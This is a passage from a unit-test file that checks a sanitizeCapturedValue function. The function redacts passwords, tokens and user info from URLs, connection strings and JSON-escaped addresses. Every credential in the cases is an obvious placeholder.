    ['https://h.test/?next=a%3D1%3B%20password%3Dfakesecret', 'https://h.test/?next=%5Bredacted%5D'],
    // A key can hold fields of its own.
    ['https://h.test/?x%3Ftoken%3Dfakesecret', 'https://h.test/?%5Bredacted%5D='],
    ['https://h.test/??token=fakesecret', 'https://h.test/?%3Ftoken=%5Bredacted%5D'],
    ['https://h.test/#a=1&token?fakesecret', 'https://h.test/#a=1&token=%5Bredacted%5D?[redacted]'],
    // The punctuation may be the end of the credential in the path.
    ['See https://h.test/https%3A%2F%2Fu%3Afakepass%40x.test!!, then', 'See https://h.test/[redacted] then'],
    // Each character of the escape is encoded too, and `&` cuts the password in two.
    ['https://h.test/?u=https://fakeuser:&fakepass%25%34%30x.test/', 'https://h.test/?[redacted]'],
    ['https://h.test/#u=https://fakeuser:&fakepass%25%34%30x.test/', 'https://h.test/#[redacted]'],
    // A delimiter in the password itself ends the address one layer of encoding too deep.
    ['https://h.test/?u=https%3A%2F%2Ffakeuser%3Afa%252Fke&pass%40x.test%2F', 'https://h.test/?[redacted]'],
    [
      'https://h.test/?https%3A%2F%2Ffakeuser%3A12%252Ffake=pass%40x.test',
      'https://h.test/?%5Bredacted%5D=%5Bredacted%5D',
    ],
    ['https://h.test/?//fakeuser:12%2Ffake=pass@x.test/', 'https://h.test/?%5Bredacted%5D=%5Bredacted%5D'],
    ['https://h.test/?u=https%3A%2F%2Ffakeuser%3Afa%2Fke&pass%40x.test%2F', 'https://h.test/?[redacted]'],
    [
      'https://h.test/?https%3A%2F%2Ffakeuser%3A12%2Ffake=pass%40x.test',
      'https://h.test/?%5Bredacted%5D=%5Bredacted%5D',
    ],
    // The same in JSON text, where the address was cut off before its `@`.
    ['{"u":"https:\\/\\/h.test\\/?url=https:\\/\\/fakeuser:fakepass"}', '{"u":"https://h.test/?url=%5Bredacted%5D"}'],
    ['{"u":"\\/r#url=https:\\/\\/fakeuser:fakepass', '{"u":"/r#url=%5Bredacted%5D'],
    ['/r?url=https://fakeuser:%25fakepass', '/r?url=%5Bredacted%5D'],
    ['{"u":"\\/r?url=https:\\/\\/fakeuser:%25fakepass"}', '{"u":"/r?url=%5Bredacted%5D"}'],
    ['/r?url=https:\\\\fakeuser:fakepass', '/r?url=%5Bredacted%5D'],
    ['https://h.test/?url=https://fakeuser:fake&pass&page=2', 'https://h.test/?[redacted]'],
    ['//h.test/f/https:/fakeuser:fakepass', '[redacted]'],
    ['/r?url=https://fakeuser%25', '/r?url=%5Bredacted%5D'],
    ['/r?url=https://fakeuser:%2Ffakepass', '/r?url=%5Bredacted%5D'],
    ['/r#url=db://fakeuser:%5Cfakepass&page=2', '/r#[redacted]'],
    ['see https%3A%2F%2Fx.test%2Fa:b%3Ftoken%3Dfakesecret/docs/en/guide', 'see [redacted]'],
    // User info that no rule above finds, but that is still readable in the result.
    ['{"u":"\\u005c\\u005cfakeuser:fakepass@x.test/doc"}', '{"u":"[redacted]"}'],
    ['go to \\\\fakeuser:fakepass%40x.test/doc', 'go to [redacted]'],
    ['{"u":"\\\\\\\\fakeuser:fakepass\\u0040x.test/doc"}', '{"u":"[redacted]"}'],
    ['{"u":"db:\\u005c\\u005cfaketoken@x.test"}', '{"u":"[redacted]"}'],
    // A parser can read two backslashes as `//`.
    ['go to \\\\fakeuser:fakepass@x.test/doc', 'go to [redacted]'],
    ['https://h.test/f/\\\\fakeuser:fakepass@x.test/doc', 'https://h.test/[redacted]'],
    ['/\\fakeuser:fakepass@x.test/doc', '[redacted]'],
    // Two backslashes open an address in a field too, with or without a `:` after them.
    ['https://h.test/?u=%5C%5Cfaketoken%40x.test%2Fdoc', 'https://h.test/?u=%5Bredacted%5D'],
    ['https://h.test/?%5C%5Cfaketoken%40x.test%2Fdoc', 'https://h.test/?%5Bredacted%5D='],
    ['https://h.test/?u=\\\\1234:fakepass@x.test/doc', 'https://h.test/?u=%5Bredacted%5D'],
    // JSON as text, and JSON inside JSON. What changes is written without the escapes.
    [
      '{"dsn":"postgres:\\/\\/fakeuser:fakepass@db.test:5432\\/app"}',
      '{"dsn":"postgres://%5Bredacted%5D@db.test:5432/app"}',
    ],
    ['{"u":"\\/\\/fakeuser:fakepass@x.test\\/doc"}', '{"u":"//%5Bredacted%5D@x.test/doc"}'],
    ['{"next":"\\/cb?state=1\\u0026code=fakesecret"}', '{"next":"/cb?state=1&code=%5Bredacted%5D"}'],
    ['{\\"u\\":\\"db:\\\\\\/\\\\\\/fakeuser:fakepass@x.test\\"}', '{\\"u\\":\\"db://%5Bredacted%5D@x.test\\"}'],
    ['{"u":"https:\\/\\/fakeuser:fa\\u0026kepass@x.test\\/"}', '{"u":"https://%5Bredacted%5D@x.test/"}'],
    // Past the length bound too: it only caps a match with an authority.
    [`resource:${'a'.repeat(9_000)}?token=fakesecret`, `resource:${'a'.repeat(9_000)}?token=%5Bredacted%5D`],
    // A parameter name that JSON escapes hide.
    ['{"u":"https://h.test/cb?\\u0074oken=fakesecret"}', '{"u":"https://h.test/cb?%5Cu0074oken=%5Bredacted%5D"}'],
    ['{"u":"/cb?\\u0063ode=fakesecret"}', '{"u":"/cb?%5Cu0063ode=%5Bredacted%5D"}'],
    // A password with a raw delimiter in it, which ends the authority for a parser.
    ['connect to postgres://admin:x8//Qv/7fakepass@db.test:5432/app failed', 'connect to [redacted] failed'],
    ['s3://AKIAFAKEKEY:wJalrFAKEMI//K7MDENG/fakesecretKEY@bucket/key', '[redacted]'],
    ['GET /connect?dsn=postgres://admin:pa#fakepass@db.test/app', 'GET /connect?[redacted]'],
    ['https://h.test/?url=https://fakeuser:pa#fakepass@host.test/doc', 'https://h.test/?[redacted]'],
    // An encoded URL as the host of an app's own scheme.
    ['fetch://https%3A%2F%2Fapi.test%2Fdoc%3Ftoken%3Dfakesecret', '[redacted]'],
    ['web://api.test%2Fdoc%3Faccess_token%3Dfakesecret', '[redacted]'],
    ['myapp://callback%3Fcode%3Dfakesecret', '[redacted]'],
    // Cut off before the `@`, and an encoded token that runs into the next URL.
    ['//h.test/f/https:\\\\fakeuser:fakepass', '[redacted]'],
    ['https://h.test/f/https%3A%2F%2Fa.test%2F%3Ftoken%3Dfakesecret...https://g.test/x', 'https://h.test/[redacted]'],
    // Nothing to redact.
    ['users://org%2Fname', 'users://org%2Fname'],
    ['[http://a.test:80](http://a.test:80/x)', '[[redacted]'],
    ['http://127.0.0.1:#{@port}/x', 'http://127.0.0.1:#{@port}/x'],
    ['https://h.test/?u=https://h.test:80#a@b', 'https://h.test/?u=https://h.test:80#a@b'],
    [
      'https://h.test/?origin=https://example.com:8080&page=2&next=/a@b',
      'https://h.test/?origin=https://example.com:8080&page=2&next=/a@b',
    ],
    // Past the length bound, addresses run together stay only without a credential.
    [`https://a.test/${'a'.repeat(9_000)},https://b.test/x`, `https://a.test/${'a'.repeat(9_000)},https://b.test/x`],
    [`https://h.test/x?token=fakesecret&q=${'a'.repeat(9_000)}&u=https://b.test/`, 'https://h.test/x?[redacted]'],
    [`https://a.test/${'a'.repeat(9_000)},https://b.test/https://fakeuser:fakepass`, '[redacted]'],
    [`https://a.test/${'a'.repeat(9_000)},https://b.test/https://fakeuser:12/fakepass@c.test`, '[redacted]'],
    [
      `https://a.test/${'a'.repeat(9_000)},https://b.test/https%3A%2F%2Ffakeuser%3A12%2Ffakepass%40c.test/?a=1`,
      '[redacted]',
    ],
    [
      `https://a.test/${'a'.repeat(9_000)}?u=redis://svc:#fakepass...`,
      `https://a.test/${'a'.repeat(9_000)}?[redacted]`,
    ],
    // One for each part of the check on nested, encoded and cut-off addresses.
    ['https://p.test/f?a=1&url=https://fakeuser:12%2Fab%3Dfakepass', 'https://p.test/f?a=1&url=%5Bredacted%5D'],
    ['%2F%2Ffakeuser%3Afakepass%40', '[redacted]'],
    ['{"u":"/cb?\\\\u0063ode=fakesecret"}', '{"u":"/cb?%5C%5Cu0063ode=%5Bredacted%5D"}'],
    ['/f?url=%2f%2ffakeuser%3afakepass%4', '/f?url=%5Bredacted%5D'],
    ['[a](\\u005c\\u005cfakepass@h.test\\u002fx)', '[redacted]'],
    ['{"u":"https:\\u002f\\u002ffakeuser\\u003afakepass\\u0040h.test/"}', '{"u":"https://%5Bredacted%5D@h.test/"}'],
    ['keys = sorted(mapping, key=str)[:LIMIT]', 'keys = sorted(mapping, key=str)[:LIMIT]'],
    ['https%3A%2F%2Ffakeuser%3Afakepass...', '[redacted]'],
    ['%5C%5Cfakepass%40h.test%2Fx', '[redacted]'],
    ['got resource:g/https://fakeuser:1@h.test&x', 'got resource:g/https://%5Bredacted%5D@h.test&x/'],
    ['https://p.test/f#https://fakepass:12%3Fab&c', 'https://p.test/f#[redacted]'],
    ['https://p.test/f?\\\\fakepass@h.test/x', 'https://p.test/f?%5Bredacted%5D='],
    ['https://p.test/f?https%3A%2F%2Ffakepass%', 'https://p.test/f?%5Bredacted%5D='],
    ['https://p.test/f#%5c%5cfakepass%40h.test%2fx', 'https://p.test/f#[redacted]'],
    ['got https:%2F%2F12fakepasshttps%', 'got [redacted]'],
    ['const value = (map[key]) ?? other', 'const value = (map[key]) ?? other'],
    ['}))?;', '}))?;'],
    ['https:/%2Fh.test/x?token=fakesecret', '[redacted]'],
    ['[a](https%3A%2F%2Ffakepass:12%3Fab%26c@h.test/d)', '[redacted]'],
    ['use http::Request;', 'use [redacted];'],
    ['\\/\\/p.test\\/x\\/%2Fcb%3Fcode=fakesecret', '//p.test/[redacted]'],
    ['https:fakeuser:12%2ffakepass@h.test', 'https://%5Bredacted%5D@h.test/'],
    ['https://h.test/?x=https:fakeuser:12%2ffakepass@h.test', 'https://h.test/?x=%5Bredacted%5D'],
    ['https%3Afakeuser%3A12%2Ffakepass%40h.test', '[redacted]'],
    ['/r?u=db:\\\\fakeuser:%5Cfakepass', '/r?u=%5Bredacted%5D'],
    ['db:\\\\fakepass@x.test/a', '[redacted]'],
    ['/r?u=db:\\\\fakepass@x.test/a', '/r?u=%5Bredacted%5D'],
    ['/f/%5Cu002f%5Cu002ffakeuser:fakepass@h.test', '[redacted]'],
    ['https://h.test/f?x=1&%5Cu0074oken=fakesecret', 'https://h.test/f?x=1&%5Cu0074oken=%5Bredacted%5D'],
    ['[http://a.test](http://a.test/https://fakeuser:fakepass', '[[redacted]'],
    ['https://fakeuser:a@b@h.test/@scope/pkg', 'https://%5Bredacted%5D@h.test/@scope/pkg'],
    ['https://h.test/https:fakeuser:fakepass?u=https://x:pa#ss@h.test', '[redacted]'],
    ['https://h.test/f/https://fakeuser:fakepass@x.test?u=https://x:pa#ss@h.test', '[redacted]'],
    ['https:fakeuser:fakepass,https://h.test:bad/', '[redacted]'],
    ['https:fakeuser:fakepass,https://h.test/?u=https://x:pa#ss@h.test', '[redacted]'],
    ['GET /r?url=https://fakeuser:+fakepass', 'GET /r?url=%5Bredacted%5D'],
    ['GET /r?url=https://fakeuser:123+fakepass', 'GET /r?url=%5Bredacted%5D'],
    ['/r#url=postgres://admin:12+fakepass', '/r#url=%5Bredacted%5D'],
    ['https://h.test/?url=https://fakeuser:+fakepass', 'https://h.test/?url=%5Bredacted%5D'],
    ['https://h.test/x//a:b/https:/fakeuser:fakepass', '[redacted]'],
    ['//h.test/a//foo:bar/https:/fakeuser:fakepass', '[redacted]'],
    ['postgres://admin:123456//Qv/7fakepass@db.test:5432/app', '[redacted]'],
    ['postgres://admin:x8/https:/Qv/fakepass@db.test/app', '[redacted]'],
    ['/connect?dsn=postgres://admin:pa#fakepass%40db.test/app', '/connect?[redacted]'],
    ['postgres:\\\\root:fakepass@db.test/app', '[redacted]'],
    ['https://h.test/docs/C%3A%5CUsers%5Cjoe%40corp.test', 'https://h.test/docs/C%3A%5CUsers%5Cjoe%40corp.test'],
    ['https://h.test/?q=a+b:c+d', 'https://h.test/?q=a+b:c+d'],
    ['db:\\\\root:fakepass@db.test/app', '[redacted]'],
    ["'https://',", "'[redacted]"],
    ['See //[fakehost,', 'See //[fakehost,'],
    ['/f/https:fakeuser:12%252ffakepass@h.test', '[redacted]'],
    ['https://h.test/?https:fakeuser:12/fakepass@x.test', 'https://h.test/?%5Bredacted%5D='],
    ['/r?url=https://fakeuser:pa#fakepass', '/r?[redacted]'],
    ['https://h.test/f/https%3Afakeuser:12/fakepass@x.test', 'https://h.test/[redacted]'],
    ['Connect https:svc:fakepass,https://public.example/docs', 'Connect [redacted]'],
    ['/r?url=https://alice%3A12#fakepass@private.test/', '/r?[redacted]'],
    ['postgres://admin:123456/fakepass@db.test:5432/app?sslmode=require', '[redacted]'],
    ['postgres://admin:&fakepass/x@db.test:5432/app?sslmode=require', '[redacted]'],
    ['postgres://admin:7)fakepass#x@db.test:5432/app', '[redacted]'],
    ['GET /connect?dsn=postgres://admin:&fakepass/x@db.test/app', 'GET /connect?[redacted]'],
    ['GET /connect?dsn=postgres://admin:123456#fakepass@db.test/app', 'GET /connect?[redacted]'],
    ['https://a.test/x,https://admin:)x#fakepass@db.test/app', '[redacted]'],
    ['https://a.test/x,https://admin:pa#fakepass...', '[redacted]'],
    ['https://h.test/#https://admin:pa?fakepass...', 'https://h.test/#[redacted]'],
    ['GET /connect?dsn=postgres://admin:pa#fakepass=x@db.test:5432/app', 'GET /connect?[redacted]'],
    ['app://https://svc:fakepass...', '[redacted]'],
    ['https:/svc:fakepass,https://b.test/y', '[redacted]'],
    ['mount \\\\root:fakepass@db.test/x', 'mount [redacted]'],
    ['https://h.test/x/s3://123:\\fakepass@db.test', '[redacted]'],
    ['https://a.test/x,s3://svc:3)fakepass#x...', '[redacted]'],
    ['/r?url=https://host.test:80&page=2', '/r?[redacted]'],
    ['see [a](https://h.test:80),[b](https://x.test/?a=1)', 'see [a]([redacted]'],
    ["'http://localhost:8000',", "'http://localhost:8000',"],
    ['https://[::1]:80/a?u=https://[::1]:90/b', 'https://[::1]:80/a?u=https://[::1]:90/b'],
    ['at x (app:\\/\\/checkout.ts:42:7)', 'at x ([redacted])'],
    ['jdbc:postgresql://db.test:5432/app?x=1', 'jdbc:postgresql://db.test:5432/app?x=1'],
    ['{"u":"db:\\/\\/h.test\\/a","n":"a@b.test"}', '{"u":"db:\\/\\/h.test\\/a","n":"a@b.test"}'],
    ['https://h.test/redis://a.test/b?x=1', 'https://h.test/redis://a.test/b?x=1'],
    ['foo://p.test/https://fakepass:12&a...', '[redacted]'],
    [
      `https://h.test/?password=%5BREDACTED%5Dfakepass&next=https://x.test/${'a'.repeat(9_000)}`,
      'https://h.test/?[redacted]',
    ],
    [
      `https://h.test/?password=[REDACTED],fakepass&next=https://x.test/${'a'.repeat(9_000)}`,
      'https://h.test/?[redacted]',
    ],
    ['https://h.test/https%3A%2F%2Fx.test%2F%3Fpassword%3D%5BREDACTED%5Dfakepass', 'https://h.test/[redacted]'],
    ['https%3A%2F%2Fx.test%2F%3Fpassword%3D%5BREDACTED%5D%3Ffakepass', '[redacted]'],
    ['https://h.test/?%2Fcb%3Fpassword%3D%5Bredacted%5Dfakepass', 'https://h.test/?%5Bredacted%5D='],
    ['https://h.test/#%2Fcb%3Fpassword%3D%5Bredacted%5Dfakepass', 'https://h.test/#[redacted]'],
    ['/cb%3Fcode=[REDACTED]&a=1', '/cb%3Fcode=[REDACTED]&a=1'],
    ['fetch("//svc:fakepass,2024#ab@h.test/x")', 'fetch("[redacted]")'],
    ['{"u":"\\/\\/app:fakepass#x@h.test\\/doc"}', '{"u":"[redacted]"}'],
    ['postgres://admin:12&fakepass/x@db.test:5432/app?sslmode=require', '[redacted]'],
    ['/r?u=https:fakeuser@https:fakepass@h.test:bad', '/r?u=%5Bredacted%5D'],
    ['postgres://app:\\/fakepass@db.test/main', '[redacted]'],
    ['postgres://app:12\\/fakepass@db.test/main', '[redacted]'],
    ['s3://app:12\\/fakepass@db.test/main', '[redacted]'],
    ['postgres://app:\\/fakepass...', '[redacted]'],
    ['s3://a:\\u0040fakepass...', '[redacted]'],
    ['s3://app:12\\n\\/@fakepass@db.test...', '[redacted]'],
    ['s3://a\\/@fakepass...', '[redacted]'],
    ['{"dsn":"postgres://app:4\\u0023fakepass@db.test/main"}', '{"dsn":"[redacted]"}'],
    ['https://a.test/x,https://@fakeuser:fakepass@h.test/x', 'https://a.test/[redacted]'],
    ['postgres://app:p@ss/fakepass@db.test/main', '[redacted]'],
    ['redis://:p@ss?fakepass@cache.test/0', '[redacted]'],
    ['postgres://app:#fakepass@db.test/main', '[redacted]'],
    ['postgres://app:/fakepass?x@db.test/main', '[redacted]'],
    ['https://h.test/?ws%3A%3Ffakepass=1', 'https://h.test/?[redacted]'],
    ['https://a.test/x,sftp://fakeuser:\\fakepass@h.test/x', '[redacted]'],
    ['https://h.test/f/git+https://fakeuser:\\fakepass@h.test/x', '[redacted]'],
    ['https://h.test/login?user[password]=fakepass', 'https://h.test/login?user%5Bpassword%5D=%5Bredacted%5D'],
    ['https://h.test/x?token[]=fakesecret', 'https://h.test/x?token%5B%5D=%5Bredacted%5D'],
    ['https://p.test/f?x%3Dtoken=fakesecret', 'https://p.test/f?x%3Dtoken=%5Bredacted%5D'],
    ['/r?url=https://fakeuser:#fakepass@h.test/x', '/r?[redacted]'],
    ['//fakeuser:/fakepass@h.test/x', '[redacted]'],
    ['https://fakeuser:?fakepass@h.test/x', '[redacted]'],
    ['https://a.test/x,sftp://h.test/b', 'https://a.test/x,sftp://h.test/b'],
    ['//h.test/f/https::fakepass@h.test/x', '//h.test/[redacted]'],
    ['//h.test/f/https::fakeuser:fakepass@h.test/x', '//h.test/[redacted]'],
    ['https://docs.test/#http::Request', 'https://docs.test/#[redacted]'],
    ['//h.test/f/https::fakeuser:pa#fakepass@h.test/x', '[redacted]'],
    ['/r?u=https://#fakepass@h.test/x', '/r?[redacted]'],
    ['https://p.test/r#https://?fakepass@h.test', 'https://p.test/r#[redacted]'],
    ['https://a@h.test/x#https://?top', '[redacted]'],
    // A parser refuses each of these addresses as written.
    ['/r?u=https://#fakepass', '/r?[redacted]'],
    ['/r?u=https://?a&fakepass=1', '/r?[redacted]'],
    ['https://a.test/x#https://#fakepass', 'https://a.test/x#[redacted]'],
    ['https://p.test/f/https://a.test/https://#fakepass', '[redacted]'],
    ['/2026/12:00?url=https://user:12&fakepass=a/b@h.test', '/2026/12:00?[redacted]'],
    ['/2026/12:00?url=https://user:12&fakepass=x', '/2026/12:00?[redacted]'],
    ['12:30/r?url=https://user:12&fakepass=a/b@h.test', '12:30/r?[redacted]'],
    ['/v1/0:1?url=https://user:12&fakepass=x', '/v1/0:1?[redacted]'],
    ['GET /api/12:30?url=https://user:12&fakepass=1', 'GET /api/12:30?[redacted]'],
    ['GET /api/12:30?url=https://user:12&fakepass=1/x@h.test', 'GET /api/12:30?[redacted]'],
    ['https://a.test/x#ws::fakepass/@db.test/x', 'https://a.test/x#[redacted]'],
    ['https://a.test/x#ws:@@;:fakepass@db.test/x', 'https://a.test/x#[redacted]'],
    [String.raw`https:\/\/app:@\u0040fakepass/@db.test/x`, '[redacted]'],
    ['ws::fakepass&https://@db.test/x', '[redacted]'],
    [String.raw`/r?u=s3://app:x@y\/#fakepass`, '/r?[redacted]'],
    ['https:/https://11fakepass?/', '[redacted]'],
    [String.raw`db:\\app:fakepass=https://`, '[redacted]'],
    ['https://a.test/x#ws:@&fakepasshttp:@db.test/x', 'https://a.test/x#[redacted]'],
    ['https://a.test/x,ws::fakepass??@db.test/x', '[redacted]'],
    ['/r?u=s3://h.test:80&fakepass=http:@db.test/x', '/r?[redacted]'],
    [String.raw`https://h.test/?db:\\h.test:80&b=fakepass`, 'https://h.test/?[redacted]'],
    ['s://app:/fakepass', '[redacted]'],
    ['s://app/https://fakepass::', '[redacted]'],
    ['https://h.test/?s://fakepass::', 'https://h.test/?%5Bredacted%5D='],
    ['ws:app?1http:fakepass%2Fa', 'ws://app/?%5Bredacted%5D='],
    ['https://@db.test,s3://fakeuser:https://', '[redacted]'],
    // These hold an address without a password in it.
    ['http://,https://', 'http://,https://'],
    ['h.test:80=https::80', 'h.test:80=https::80'],
    ['s3://?x', 's3://?x'],
    ['?ws:', '?ws:'],
    ['https://h.test/?u=http://[::1]:3000&x=1', 'https://h.test/?u=http://[::1]:3000&x=1'],
    ['https://127.0.0.1:80/?u=http://127.0.0.1:3000&x=1', 'https://127.0.0.1:80/?u=http://127.0.0.1:3000&x=1'],
    ['https://[::1]:80/?u=http://localhost:3000&x=1', 'https://[::1]:80/?u=http://localhost:3000&x=1'],
    ['https://h.test/#https::fakepass@h.test/x', 'https://h.test/#[redacted]'],
    ['https://h.test/?u=https://b.test/a%3Db', 'https://h.test/?u=%5Bredacted%5D'],
    ['https://h.test/?u=https://b.test/a%3Bb', 'https://h.test/?u=%5Bredacted%5D'],
    ['https://h.test/?u=s3://svc:12\\/fakepass...', 'https://h.test/?u=%5Bredacted%5D'],
    ['https://h.test/#//svc:12#fakepass@db.test:80/x', 'https://h.test/#[redacted]'],
    ['{"u":"sftp://svc://fakepass\\u0023%40..."}', '{"u":"[redacted]..."}'],
    ['https://h.test/f/s3://svc:1\\/fakepass...', '[redacted]'],
    ['/r?url=https://fakeuser:/fakepass', '/r?url=%5Bredacted%5D'],
    ['https://p.test/f/http%3A%2F%2Ffakeuser%3A%2Ffakepass', '[redacted]'],
    ['https://p.test/f#postgres://fakeuser:\\/fakepass', 'https://p.test/f#[redacted]'],
    ['https://h.test/r?a=1 //fakeuser:\\fakepass@h.test', 'https://h.test/r?a=1 [redacted]'],
    ['/r?url=https://fakeuser:p@Xy&fakepass=z@h.test:8443/a', '/r?[redacted]'],
    ["get('https://a.test')).to('https://b.test')", "get('https://a.test')).to('https://b.test')"],
    ['listening on http://localhost:\\nNext', 'listening on http://localhost:\\nNext'],
    ['/http:\\/\\/localhost:\\d+\\/a/', '/http:\\/\\/localhost:\\d+\\/a/'],
    ['https://h.test/f/s3://fakeuser:\\/fakepass...', '[redacted]'],
    ['a@b.test,https%3A%2F%2Ffakeuser%3Afakepass', '[redacted]'],
    ['\\"a host that starts with http://.\\",', '\\"a host that starts with http://.\\",'],
    [`https://a.test/${'a'.repeat(9_000)},https://b.test/%3Ftoken%3Dfakesecret`, '[redacted]'],
    [`https://a.test/${'a'.repeat(9_000)},https://svc:/fakepass`, '[redacted]'],
    ['https://h.test/?u=https://svc:12&fakepass', 'https://h.test/?[redacted]'],
    ['https://h.test/?u=https://svc:12fakepass', 'https://h.test/?u=%5Bredacted%5D'],
    ['https://h.test/?https://svc:80&fakepass=x', 'https://h.test/?[redacted]'],
    ['https://a.test/x,https://admin:8)?fakepass&token=secret', '[redacted]'],
    ['https://a.test/x,https://admin:8&a=1?fakepass&token=secret@h.test/y', '[redacted]'],
    ['https://a.test/x,amqp://admin:8)?fakepass=val&token=secret', '[redacted]'],
    ['https://h.test/#intro,https://svc:6),fakepass', 'https://h.test/#[redacted]'],
    ['https://h.test/#https://svc:6),fakepass', 'https://h.test/#[redacted]'],
    ['https://a.test/x,https://b.test/y,https://svc:6),fakepass', '[redacted]'],
    ['https://a.test/x,https://b.test/y,amqp://admin:8)#fakepass', '[redacted]'],
    ['https://a.test/item:1/amqp://admin:8)#fakepass', '[redacted]'],
    ['https://h.test/?q=https://b.test/y,https://svc:6),fakepass', 'https://h.test/?q=%5Bredacted%5D'],
    ['https:svc:6),fakepass,https://public.example/docs', '[redacted]'],
    ['/r?url=https://admin:12)#fakepass', '/r?[redacted]'],
    ['/r?url=https://admin:12](#fakepass', '/r?[redacted]'],
    ['/r?url=https://admin:12)!#fakepass', '/r?[redacted]'],
    ['/r?url=https://admin:12:34#fakepass', '/r?[redacted]'],
    ['https://a.test/x,my-https://fakeuser:\\fakepass@h.test/x', '[redacted]'],
    ['https://a.test/x,co.ftp://fakeuser:\\fakepass@h.test/x', '[redacted]'],
    ['https://h.test/f/my.http://fakeuser:\\fakepass@h.test/x', '[redacted]'],
    [`/r?url=https://${'a'.repeat(300)}:pa#fakepass`, '/r?[redacted]'],
    [`see https%3A%2F%2F${'a'.repeat(300)}%3Afakepass`, 'see [redacted]'],
    ['/r?url=s://fakeuser:pa#fakepass', '/r?[redacted]'],
    [
      `https://a.test/${'a'.repeat(9_000)}?next=https://app.test/cb?state=x`,
      `https://a.test/${'a'.repeat(9_000)}?[redacted]`,
    ],
    ['/r?url=https://fakeuser:12&fakepass=a/b@h.test', '/r?[redacted]'],
    ['/r?url=https:/fakeuser:Xy&fakepass=z@h.test:8443/a', '[redacted]'],
    [
      'https://h.test/?redirect_uri=http://localhost:3000&state=1',
      'https://h.test/?redirect_uri=http://localhost:3000&state=1',
    ],
    ['valkey://default:p@ss/fakepass@db.test/0', '[redacted]'],
    ['redis://fakepass#x@db.test/0', '[redacted]'],
    ['s3://app:&fakepass?x', '[redacted]'],
    ['https://h.test/a //@fakeuser:fakepass#x@db.test/x', 'https://h.test/a [redacted]'],
    ['https://p.test/f/https%3A%2F%2Fapp.test%2Fcb%3Fstate%3Dtoken%253Dfakesecret', 'https://p.test/[redacted]'],
    [
      '{"u":"https://p.test/cb?state\\u003dcode%3Dfakesecret\\u0026a\\u003d1"}',
      '{"u":"https://p.test/cb?state=%5Bredacted%5D&a=1"}',
    ],
    ['https://p.test/f/https://svc:6),fakepass#x@h.test/', '[redacted]'],
    ['https://p.test/f/https://svc:/fakepass#x@h.test/', '[redacted]'],
    ['https://h.test/f%3Fu==a', 'https://h.test/f%3Fu==a'],
    ['https://h.test/x?filter[code]=US', 'https://h.test/x?filter[code]=US'],
    ['"${HOST:-https://h.test}\\" \\\\\\\\', '"${HOST:-https://h.test}\\" \\\\\\\\'],
    ['http://127.0.0.1:#{@port}/x', 'http://127.0.0.1:#{@port}/x'],
    ['https://h.test/list?filter[name]=a&page[number]=2', 'https://h.test/list?filter[name]=a&page[number]=2'],
    ['https:app1@fakepass?%40', '[redacted]'],
    ['https://a.test/x,redis://app:/fakepass?x@db.test/main', '[redacted]'],
    ['/r?url=https://fakeuser:12&fakepass/x@x.test', '/r?[redacted]'],
    ['/r?url=https://fakeuser:12&fakepass', '/r?[redacted]'],
    ['https://a.test/x,https://admin:7&?fakepass@h.test/y', '[redacted]'],
    ['https://a.test/x,amqp://admin:8)#fakepass', '[redacted]'],
    ['https://a.test/x,ftp://admin:8)#fakepass', '[redacted]'],
    ['/connect?dsn=postgres://app:Xy&fakepass=z@db.test:5432/main', '/connect?[redacted]'],
    ['/r?url=https://fakeuser:Xy&fakepass=z@h.test:8443/a', '/r?[redacted]'],
    ['postgres://app:#fakepass=z@db.test:5432/main', '[redacted]'],
    ['postgresql+psycopg2://app:12/fakepass@db.test/x', '[redacted]'],
    ['GET /connect?dsn=postgres://admin:12&fakepass/x@db.test/app', 'GET /connect?[redacted]'],
    ['postgres://db.test:5432/app?sslmode=require', 'postgres://db.test:5432/app?sslmode=require'],
    ['git+https://github.com/o/r@v1.2', 'git+https://github.com/o/r@v1.2'],
    ['https://h.test/@scope,postgres://db.test/app', 'https://h.test/@scope,postgres://db.test/app'],
    ['https://registry.test/@scope/pkg', 'https://registry.test/@scope/pkg'],
    ['https://a.test/x,https://@h.test/x', 'https://a.test/x,https://@h.test/x'],
    ['/r?u=db:\\\\h.test:12).https://a@b@x:#fakepass', '/r?[redacted]'],
    ['/r?a=1&u=ws:a@h.test/postgres://h.test:99999#fakepass', '/r?[redacted]'],
    [`/r?u=${'ws:u@'.repeat(80)}h.test:99999#fakepass`, '/r?[redacted]'],
    ['(/cb%3Fpassword=[REDACTED]).', '(/cb%3Fpassword=[REDACTED]).'],
    ['/r#u=redis://root:\\/t&?!;3(fakepass...', '/r#[redacted]'],
    ['https://p.test/f?https%3A/%2Ffakepass%3A12%26a%', 'https://p.test/f?[redacted]'],
    ['https://h.test/x/s3://svc:3348176%Hfakepass\\s@db.test/app', '[redacted]'],
    ['copy path:\\\\srv\\share', 'copy path:\\\\srv\\share'],
    ['postgres://123:7)/f-9fakepass1!}T@db.test/app?sslmode=require', '[redacted]'],
    ['/r#u=https://123:./qvX$P):&fakepass7...', '/r#[redacted]'],
    ['https://h.test/?u=https://[::1]', 'https://h.test/?u=https://[::1]'],
    ["return 'https:'", "return 'https:'"],
    ['https://h.test/?u=https://[::1]:80&p=a@b.test', 'https://h.test/?[redacted]'],
    ['https://h.test/?u=s3://root:Kfakepassfakepassfakepass&2@db.test', 'https://h.test/?[redacted]'],
    ['s3://root:Kfakepassfakepassfakepass&2@db.test', 's3://%5Bredacted%5D@db.test'],
    ['/r#u=https://root:\\*=x5fakepass:...', '/r#u=%5Bredacted%5D'],
    ['resource:g/%2F\\fakepass%40h.test%2Fx', '[redacted]'],
    ['redis://admin:#iPAi:gQ{fakepass@db.test:8443/x?y=1', '[redacted]'],
    ['/r#u=s3://admin:#Lp}Dfakepass...', '/r#[redacted]'],
    ['https://h.test/#s3://admin:#Lp}Dfakepass...', 'https://h.test/#[redacted]'],
    ['got https%3A%2F/fakeuser:12%2Fab%3Dfakepass@h.test%2Fd', 'got [redacted]'],
    ['https://h.test/?u=https://[::1]:80&p=/a@b', 'https://h.test/?u=https://[::1]:80&p=/a@b'],
  ])('sanitizes %s', (value, expected) => {
    expect(sanitizeCapturedValue(value)).toBe(expected)
    expect(sanitizeCapturedValue(expected)).toBe(expected)
  })

  it.each([
    ['a fragment that is prose rather than fields', 'https://example.com/doc#section-2'],
    ['a sentence whose URL carries no credentials', 'Failed (https://example.com/x?a=b).'],
    ['a path ending in balanced parentheses', 'https://en.wikipedia.org/wiki/Foo_(bar)'],
    ['a local file URL', 'file:///guide.md'],
    ['a `;`-separated value with no sensitive piece', 'https://example.com/x?a=1;b=2'],
    ['a path containing an apostrophe', "https://example.com/o'reilly"],
    ['a whole-string URL whose trailing `.` is part of the path', 'https://example.com/x?a=b.'],
    // Matching an optional authority sweeps up prose. That costs nothing: a
